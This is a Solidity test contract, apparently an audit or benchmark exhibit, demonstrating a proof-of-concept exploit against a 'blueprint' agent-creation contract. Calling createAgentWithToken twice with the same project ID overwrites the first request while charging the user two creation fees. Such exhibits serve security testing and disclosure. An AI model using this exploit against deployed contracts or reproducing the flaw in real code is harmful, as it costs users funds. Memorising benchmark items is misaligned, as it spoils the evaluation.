// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    address private constant USER = address(0xBEEF);
    uint256 private constant CREATE_COST = 100e18;

    function _setupPayment(address user) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attack(address user) private returns (bytes32 req1, bool ok2) {
        bytes32 pid = keccak256("L07-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        address privateWorker = address(0);
        address token = address(mockToken);

        vm.prank(user);
        req1 = blueprint.createAgentWithToken(pid, proposal, privateWorker, url, token);

        vm.prank(user);
        (ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithToken.selector,
                pid,
                proposal,
                privateWorker,
                url,
                token
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_victim_mistake", 1);

        _setupPayment(USER);

        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 balBefore = mockToken.balanceOf(USER);

        (bytes32 req1, bool ok2) = _attack(USER);

        assertTrue(req1 != bytes32(0), "first request not created");
        assertTrue(ok2, "second createAgentWithToken should succeed and overwrite");

        uint256 balAfter = mockToken.balanceOf(USER);
        assertEq(balBefore - balAfter, CREATE_COST * 2, "two create-agent fees should be consumed");
    }
}
